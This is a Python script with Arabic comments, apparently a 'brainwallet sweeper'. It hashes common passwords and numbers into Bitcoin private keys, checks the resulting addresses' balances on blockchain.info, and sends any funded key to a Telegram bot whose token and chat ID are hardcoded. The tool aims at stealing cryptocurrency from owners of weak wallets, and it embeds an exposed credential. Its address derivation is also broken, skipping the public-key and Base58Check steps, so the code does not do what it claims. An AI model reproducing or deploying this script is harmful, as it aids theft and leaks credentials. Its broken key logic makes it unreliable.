#!/usr/bin/env python3
"""
Ultimate Sweeper - Single File Solution
بيشتغل على Render من غير أي ملفات إضافية
"""

import os
import sys
import subprocess
import importlib

# ================== تثبيت المكتبات المطلوبة تلقائياً ==================
required = ["requests"]
for lib in required:
    try:
        importlib.import_module(lib)
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install", lib])

# ================== الكود الرئيسي ==================
import hashlib
import requests
import time
import threading
import queue
import random

# ================== التكوين (عدل هنا مباشرة) ==================
BOT_TOKEN = "8844153204:AAHyF1-XPEAOxh6DZjBEdVGpOHQFHkabXsU"
CHAT_ID = "8213529649"

MAX_THREADS = 500
CHECK_INTERVAL = 2000
TIMEOUT = 1.5

# ================== دوال التيليجرام ==================
def send_telegram(message):
    for _ in range(2):
        try:
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
            data = {"chat_id": CHAT_ID, "text": message}
            requests.post(url, data=data, timeout=5)
            return
        except:
            time.sleep(1)

# ================== توليد المفاتيح (محاكاة سريعة) ==================
def private_to_address(hex_priv):
    try:
        sha = hashlib.sha256(bytes.fromhex(hex_priv)).digest()
        ripe = hashlib.new('ripemd160', sha).digest()
        return "1" + hashlib.sha256(ripe).hexdigest()[:33]
    except:
        return None

# ================== فحص الرصيد ==================
def check_balance(address):
    try:
        url = f"https://blockchain.info/q/addressbalance/{address}"
        response = requests.get(url, timeout=TIMEOUT)
        return int(response.text)
    except:
        return 0

# ================== بناء القائمة الضخمة ==================
def build_wordlist():
    words = set()
    
    # كلمات أساسية
    base = [
        "password", "123456", "bitcoin", "satoshi", "trust", "wallet",
        "crypto", "admin", "letmein", "qwerty", "abc123", "111111",
        "free", "money", "secret", "love", "god", "sex", "iloveyou",
        "monkey", "dragon", "master", "hello", "fuck", "hacker",
        "btc2024", "btc", "crypto2024", "blockchain", "ethereum",
        "private", "key", "seed", "phrase", "mnemonic", "recovery"
    ]
    for w in base:
        words.add(w)
        words.add(w + "123")
        words.add(w.capitalize())
        words.add(w.upper())
    
    # نطاق أرقام (1 إلى 500,000)
    for i in range(1, 500001):
        if i <= 10000:
            words.add(str(i).zfill(4))
            words.add(str(i).zfill(5))
        if i <= 1000:
            words.add("btc" + str(i))
            words.add("wallet" + str(i))
        words.add(str(i))
    
    # إضافة تركيبات سريعة
    prefixes = ["btc", "wallet", "crypto", "admin", "user", "test"]
    suffixes = ["123", "2024", "!", "@", "007", "999"]
    for p in prefixes:
        for s in suffixes:
            words.add(p + s)
    
    return list(words)

# ================== محرك الفحص ==================
def worker(q, found, checked):
    while not q.empty() and not found[0]:
        try:
            word = q.get(timeout=0.5)
            private_hex = hashlib.sha256(word.encode()).hexdigest()
            address = private_to_address(private_hex)
            if not address:
                continue
            balance = check_balance(address)
            
            with checked_lock:
                checked[0] += 1
                if balance > 0:
                    found[0] = True
                    msg = (f"💰💰💰 WALLET FOUND!\n"
                           f"Word: {word}\n"
                           f"Address: {address}\n"
                           f"Balance: {balance} SAT\n"
                           f"Private Hex: {private_hex}")
                    send_telegram(msg)
                    break
                
                if checked[0] % CHECK_INTERVAL == 0:
                    elapsed = time.time() - start_time
                    speed = checked[0] / elapsed if elapsed > 0 else 0
                    send_telegram(f"📊 فحص {checked[0]:,} | سرعة: {speed:.0f} ك/ث")
        except:
            pass
        finally:
            q.task_done()

# ================== التشغيل الرئيسي ==================
checked_lock = threading.Lock()
start_time = time.time()

def main():
    send_telegram("🔥 تشغيل Ultimate Sweeper (ملف واحد)")
    while True:
        try:
            wordlist = build_wordlist()
            q = queue.Queue()
            for w in wordlist:
                q.put(w)
            
            found = [False]
            checked = [0]
            
            send_telegram(f"🚀 بدء الفحص. المفاتيح: {len(wordlist):,}")
            
            threads = []
            for _ in range(MAX_THREADS):
                t = threading.Thread(target=worker, args=(q, found, checked))
                t.daemon = True
                t.start()
                threads.append(t)
            
            q.join()
            
            if not found[0]:
                send_telegram(f"ℹ️ انتهى الفحص. فحص {checked[0]:,} مفتاح، لا رصيد.")
            
            send_telegram("⏳ إعادة التشغيل خلال 5 ثوانٍ...")
            time.sleep(5)
            
        except Exception as e:
            send_telegram(f"⚠️ خطأ: {str(e)[:50]}")
            time.sleep(10)

if __name__ == "__main__":
    main()